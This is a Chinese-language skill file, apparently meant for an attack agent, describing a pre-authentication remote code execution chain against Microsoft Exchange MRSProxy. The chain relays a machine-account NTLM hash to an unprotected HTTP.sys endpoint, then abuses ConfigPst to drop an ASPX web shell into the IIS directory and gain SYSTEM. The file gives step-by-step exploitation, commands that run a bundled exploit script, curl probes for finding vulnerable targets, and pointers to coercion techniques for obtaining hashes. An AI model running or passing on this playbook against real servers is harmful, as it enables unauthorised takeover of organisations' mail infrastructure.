---
name: exchange-mrsproxy-preauth-rce-2026
aliases: ["mrsproxy不用登录就能打", "exchange预认证rce", "没打补丁的邮件服务器"]
description: "Use when 打 Exchange MRSProxy 预认证 RCE。"
version: 1.0.0
tags: [exchange, microsoft-exchange, mrsproxy, mailboxreplicationproxy, cve-2026-62911, 62911, httphard, ext-extended-protection, channel-binding, ntlm-relay, negotiate, machine-account, ms-exch-epi-token-serialization, wcf, imailbox-config6, pst-destination-mailbox, configpst, arbitrary-file-write, rce, preauth, unauth, system, pwn2own, orange-tsai, devcore]
---

# Exchange MRSProxy 预认证 RCE（CVE-2026-62911）

```
Orange Tsai (DEVCORE)  |  Pwn2Own Berlin 2026  |  $200,000  |  完整 SYSTEM
三洞链，核心是 MRSProxy 双端点差异
```

## 根因：同一服务两个端点，一个没开 Extended Protection

| 路径 | 宿主 | Extended Protection | 判定 |
|---|---|---|---|
| `/EWS/MRSProxy.svc` | IIS | **有** | 安全 |
| `/Microsoft.Exchange.MailboxReplicationService.ProxyService` | **HTTP.sys** | **没有** | **中继目标** |

HTTP.sys 端点接受 **Negotiate** 认证但**从不检查 channel bindings**。
把一台机器账户的 hash 中继到这个端点，Exchange 就把你当成那台机器。

**关键：机器账户默认持有 `ms-Exch-EPI-Token-Serialization`**，
所以 WCF 服务直接给全权限。

## 落文件 → RCE

进内后：
```
IMailbox_Config6()  →  filePath 参数
  └─ PstDestinationMailbox.ConfigPst()   ← 写你给什么路径就写哪里
       无扩展名检查
```

**利用：**
```
1. filePath 指向 IIS 目录（如 C:\inetpub\wwwroot\shell.aspx）
2. 调用 IMailbox_Connect()
3. 文件落地
4. 请求它 → SYSTEM
```

## 打

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch2/hypnguyen1209_CVE-2026-62911
head -40 README.md
python3 exploit.py --help
```

## 判据

```bash
# 1) 两个端点是否都活——差异本身就是面
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/EWS/MRSProxy.svc
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/Microsoft.Exchange.MailboxReplicationService.ProxyService
# 2) 后者返回 401 + WWW-Authenticate: Negotiate → 中继面在
curl -skI https://TARGET/Microsoft.Exchange.MailboxReplicationService.ProxyService | grep -i www-authenticate
```

```
L1  /ecp/ 或 /owa/ 指纹 + 版本                 → Exchange
L2  MRSProxy HTTP.sys 端点返 401 Negotiate      → 中继面在
L3  中继机器账号 hash 拿到 WCF 令牌            → 进内
L4  ConfigPst 写文件后能拉到                    → RCE
```

## 前置条件（这是真门槛）

```
① 目标必须用 Negotiate 认证（域环境，非纯 OWA 表单）
② 你手上要有一台机器账号的 NetNTLM（或能触发认证)
③ 中继链路能到 HTTP.sys 端点（445/80 可达或已有内网位置）
④ 有 HTTP.sys 端点 → 大多数 Exchange 2019/SE 默认有
```

**没有机器账号 hash 的话，先用 `ntlm-relay-coercion` 里的方法强制认证。**

## 坑

- 两步必须分开确认：**先确认中继能进**，再谈 ConfigPst 写文件。
- `ConfigPst` 的路径是 Windows 路径，带盘符；写 IIS 目录需要 Exchange 服务账号有权限（默认有）。
- 补丁修的是 HTTP.sys 端点上的 channel binding 检查，不是删端点。
- 同族：**CVE-2026-55040/63520 SharePoint**（`sharepoint-2026-unauth-rce-chain`）、
  **CVE-2026-27912 ResetNightmare**（`resetnightmare-kerberos-pwd-reset`）。

## 关联

`ntlm-relay-attack`、`ntlm-relay-coercion`、`m365-entra-attack`、`exchange-*`。
